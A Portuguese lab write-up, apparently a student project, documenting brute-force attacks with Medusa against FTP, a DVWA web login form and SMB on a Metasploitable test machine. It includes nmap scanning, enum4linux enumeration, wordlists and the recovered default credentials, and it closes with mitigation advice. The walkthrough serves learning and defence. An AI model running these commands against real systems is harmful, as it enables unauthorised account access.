# ataque-brute-force

## Objetivo

Este projeto documenta um teste de ataque de força bruta realizado em ambiente controlado, com o objetivo de compreender como ataques de força bruta funcionam contra diferentes serviços
e reconhecer vulnerabilidades comuns, como o uso de senhas fracas.



## Ferramentas utilizadas

    Kali Linux – sistema operacional usado para realizar os testes
    Medusa – ferramenta de força bruta para testar credenciais em serviços de rede
    Enum4linux – ferramenta de enumeração de informações em serviços SMB
    smbclient – utilizado para validar acesso a compartilhamentos SMB
    Alvo: metasploitable na rede (IP 192.168.56.101)



## Passo a passo


### Alcançando o IP

    ping -c 3 192.168.56.101

### Checando as portas disponiveis

    nmap -sV -p 21,22,80,445,139 192.168.56.101

   -sV checa a versão dos serviços 
   
   -p checa as portas


### Criando arquivos de usuários e senhas comuns

    echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
    echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

### Testando conexão com serviço aberto

    ftp 192.168.56.101

   sem saber usuário e senha não é possível acessar


### Ataque de força bruta via FTP

    medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6

   -U - arquivo com a lista de usuários a testar
   
   -P - arquivo com a lista de senhas a testar
   
   -M ftp - define o serviço alvo como FTP
   
   -t 6 - número de tentativas simultâneas (threads)


### Testando conexão novamente

    ftp 192.168.56.101

   user: msfadmin
   
   pass: msfadmin

   login realizado com sucesso

----------------------------------------------------------------------------------------------------------------------
### através do navegador Firefox

    192.168.56.101/dvwa/login.php

   na aba desenvolvedor checamos os parâmetros:
   username,
   password,
   Login

### Invasão web com medusa

    medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
    -m PAGE:'/dvwa/login.php' \
    -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
    -m 'FAIL=Login failed' -t 6


### Acesso web

   username: admin
   
   password: password

   login realizado com sucesso

--------------------------------------------------------------------------------------------------------------------
## Validação de acesso via SMB


### Enumeração de usuários com Enum4linux

    enum4linux -a 192.168.56.101 | tee enum4_output.txt

   -a - ativa todas as técnicas de enumeração disponíveis
   tee - exibe a saída na tela e, ao mesmo tempo, salva em um arquivo (enum4_output.txt)

    less enum4_output.txt

   lerá o que o comando imprimiu dentro do arquivo


### Criando wordlists

    echo -e "user\nmsfadmin\nservice" > smb_users.txt
    echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt


### Aplicando a medusa

    medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50

   -M para indicar o ataque no smbnt
   
   -T 50 para até 50 hosts paralelos

   Access Found
     User: msfadmin
     Password: msfadmin
  
  
### Conectando no acesso encontrado

    smbclient -L //192.168.56.101 -U msfadmin

   Password for [WORKGROUP\msfadmin]: msfadmin

  Login realizado com sucesso

## Conclusão e medidas de mitigação

Esse teste demonstra como senhas fracas ou reutilizadas podem ser facilmente descobertas por ferramentas automatizadas de força bruta. Como medidas de proteção é recomendado:

- Uso de senhas fortes e únicas
- Bloqueio de conta por IP após um número limitado de tentativas
- Autenticação multifator (MFA)
- Monitoramento e alertas de tentativas de login suspeitas
- Desativação de serviços desnecessários (como SMB/FTP quando não utilizados)

